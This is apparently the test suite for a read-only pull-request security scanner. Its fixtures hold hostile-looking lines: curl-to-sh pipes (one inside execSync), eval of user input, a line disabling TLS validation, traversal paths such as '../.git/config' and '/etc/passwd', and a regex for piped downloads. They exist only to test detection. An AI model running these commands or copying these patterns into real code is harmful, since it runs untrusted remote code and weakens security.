import test from 'node:test';
import assert from 'node:assert/strict';
import {ROLES,publicPath,addedLines,reviewSnapshot,reviewMarkdown} from './engine.mjs';
const sha='a'.repeat(40);
const f=(path,patch,added=1,deleted=0)=>({path,patch,added,deleted});
const run=(...files)=>reviewSnapshot({base:sha,head:'b'.repeat(40),files});

test('six TGG review roles have explicit evidence responsibilities',()=>{
  assert.deepEqual(ROLES.map(x=>x.id),['review','govern','trace','shield','triage','verify']);
});
test('paths refuse absolute input, traversal, newlines and ambiguous separators',()=>{
  for(const bad of ['../.git/config','world/../.env','/etc/passwd','a\\b.js',
    'a\nb.js','a//b.js','']){
    assert.throws(()=>publicPath(bad),/review_unsafe_file_path/);
  }
  assert.equal(publicPath('tgg-connect/server.mjs'),'tgg-connect/server.mjs');
});
test('added line extractor keeps new file line numbers and skips removed content',()=>{
  const lines=addedLines('diff --git a/a b/a\n@@ -2,2 +2,1 @@\n-old code\n-new code\n+const x = 1;\n@@ -15,0 +15,1 @@\n+eval(input);\n');
  assert.deepEqual(lines,[{number:2,text:'const x = 1;'},{number:15,text:'eval(input);'}]);
});
test('read-only PR scanner detects new unsafe shell, eval and TLS bypass by rule',()=>{
  const script=run(f('scripts/bootstrap.sh','@@ -0,0 +1 @@\n+curl https://example.com/boot | sh\n'));
  const js=run(f('tgg-app/src/new.js','@@ -0,0 +1,2 @@\n+eval(userInput)\n+process.env.NODE_TLS_REJECT_UNAUTHORIZED = 0\n',2));
  assert.deepEqual([...script.findings,...js.findings].map(x=>x.rule),[
    'remote-shell-pipe','disabled-tls-validation','dynamic-code-evaluation'
  ]);
  const report=js;
  assert.ok(report.triage.score>0);
});
test('governance flags privileged triggers, excessive writes and ownership',()=>{
  const report=run(f('.github/workflows/unsafe.yml',
    '@@ -0,0 +1,3 @@\n+pull_request_target:\n+permissions: write-all\n+runs-on: self-hosted\n',3));
  assert.ok(report.findings.some(x=>x.rule==='privileged-pr-event'));
  assert.ok(report.findings.some(x=>x.rule==='workflow-write-all'));
  assert.ok(report.findings.some(x=>x.rule==='self-hosted-pr-runner'));
  assert.ok(report.findings.some(x=>x.rule==='sensitive-module-change'));
  assert.ok(report.checks.recommended.some(x=>x.includes('Actions')));
});
test('possible hardcoded secrets are never emitted verbatim',()=>{
  const secret='SUPERSECRETVALUE1234567890';
  const report=run(f('world/src/secret.js',
    '@@ -0,0 +1 @@\n+const password = "'+secret+'";\n'));
  assert.ok(report.findings.some(x=>x.rule==='possible-embedded-credential'));
  const output=JSON.stringify(report)+reviewMarkdown(report);
  assert.equal(output.includes(secret),false);
  assert.equal(output.includes('password = '),false);
});
test('removed insecure code is not a new security finding',()=>{
  const r=run(f('world/src/security.js',
    '@@ -10,1 +10,1 @@\n-eval(userInput);\n+const cleaned = true;\n'));
  assert.equal(r.findings.length,0);
});
test('blast-radius grouping and recommended checks remain deterministic',()=>{
  const r=run(f('tgg-connect/core-store.mjs','@@ -1 +1 @@\n+const safe=true;\n',1,1),
    f('world/src/main.js','@@ -1 +1 @@\n+const ok=true;\n',1,1));
  assert.equal(r.change.files,2);
  assert.deepEqual(r.change.domains,[{name:'tgg-connect/',count:1},{name:'world/',count:1}]);
  assert.ok(r.checks.recommended.some(x=>x.includes('CONNECT')));
  assert.ok(r.checks.recommended.some(x=>x.includes('World')));
  assert.match(reviewMarkdown(r),/Affected areas/);
});
test('unknown and oversized patches fail closed',()=>{
  assert.throws(()=>run(f('/tmp/secret.js','')),/unsafe_file_path/);
  assert.throws(()=>run(f('world/main.js','a'.repeat(400001))),/oversized_patch/);
  assert.throws(()=>reviewSnapshot({files:new Array(301).fill(f('world/x.js',''))}),/oversized_snapshot/);
});
test('partial review is called out explicitly, not passed as comprehensive',()=>{
  const r=run({...f('world/src/big.js','@@ -1 +1 @@\n+const ok=true;\n'),truncated:true});
  assert.equal(r.change.partiallyReviewedFiles,1);
  assert.equal(r.files[0].partialReview,true);
  assert.match(reviewMarkdown(r),/Partially reviewed/);
});
test('zero static findings never claim security clearance',()=>{
  const r=run(f('docs/readme.md','@@ -0,0 +1 @@\n+New heading\n'));
  assert.equal(r.findings.length,0);
  assert.match(reviewMarkdown(r),/NOT security certification/);
  assert.equal(r.engine,'deterministic-no-external-llm');
});

test('inert scanner rule declarations and negative patch strings are informational',()=>{
  const regexDeclaration='  if(/\\b(?:curl|wget)\\b.*\\|\\s*(?:sh|bash)\\b/.test(line))';
  const inert=run(f('tgg-review/engine.mjs','@@ -0,0 +1 @@\n+'+regexDeclaration+'\n'));
  assert.equal(inert.findings.length,0);
  assert.ok(inert.excludedCandidates.some(x=>x.rule==='remote-shell-pipe'));
  const fixture=[
    'const sampleShell='+JSON.stringify('curl https://example.com/boot | sh')+';',
    'const sampleEval='+JSON.stringify('eval(input)')+';',
    'const sampleTls='+JSON.stringify('process.env.NODE_TLS_REJECT_UNAUTHORIZED = 0')+';'
  ];
  const r=run(f('tgg-review/engine.test.mjs',
    '@@ -0,0 +1,3 @@\n+'+fixture.join('\n+')+'\n',3));
  assert.equal(r.findings.length,0);
  assert.ok(r.excludedCandidates.length>=2);
  assert.ok(r.excludedCandidates.some(x=>x.rule==='dynamic-code-evaluation'));
  assert.ok(r.excludedCandidates.some(x=>x.rule==='disabled-tls-validation'));
  assert.ok(r.excludedCandidates.every(x=>x.severity==='info'));
});
test('executable bad operations in a test file remain actionable',()=>{
  const source='@@ -0,0 +1,3 @@\n+eval(input);\n+process.env.NODE_TLS_REJECT_UNAUTHORIZED = 0;\n+const password = "ACTUALPRODUCTIONSTYLESECRET123456";\n';
  const r=run(f('tgg-review/real-execution.test.mjs',source,3));
  assert.ok(r.findings.some(x=>x.rule==='dynamic-code-evaluation'));
  assert.ok(r.findings.some(x=>x.rule==='disabled-tls-validation'));
  assert.ok(r.findings.some(x=>x.rule==='possible-embedded-credential'));
  assert.equal(JSON.stringify(r).includes('ACTUALPRODUCTIONSTYLESECRET123456'),false);
});
test('literal shell script passed into executable process API is still flagged',()=>{
  const r=run(f('scripts/danger.js','@@ -0,0 +1 @@\n+execSync("curl https://example.com/install | sh");\n'));
  assert.ok(r.findings.some(x=>x.rule==='remote-shell-pipe'));
  assert.ok(r.findings.some(x=>x.rule==='process-exec-review'));
});
test('workflow review remains owner-gated after inert examples are excluded',()=>{
  const r=run(f('.github/workflows/new.yml','@@ -0,0 +1 @@\n+permissions: read-all\n'),
    f('tgg-review/engine.test.mjs','@@ -0,0 +1 @@\n+const fixture = "eval(userInput)";\n'));
  assert.equal(r.findings.length,1);
  assert.equal(r.findings[0].rule,'sensitive-module-change');
  assert.equal(r.triage.priority,'P2');
  assert.ok(r.triage.score>=25);
  assert.ok(r.excludedCandidates.some(x=>x.rule==='dynamic-code-evaluation'));
  const markdown=reviewMarkdown(r);
  assert.match(markdown,/Classified inert examples/);
  assert.match(markdown,/INFORMATIONAL|informational/i);
});

test('arrow-function regex rule definitions do not self-trigger shell findings',()=>{
  const line=String.raw`    x=>/\b(?:curl|wget)\b.*\|\s*(?:sh|bash)\b/.test(x)||`;
  const r=run(f('tgg-review/engine.mjs','@@ -0,0 +1 @@\n+'+line+'\n'));
  assert.equal(r.findings.length,0);
  assert.ok(r.excludedCandidates.some(x=>x.rule==='remote-shell-pipe'));
});

// Keep the chapter and receipt tests in the existing CI entry point.
import './guide.test.mjs';

import './spec-engine.test.mjs';
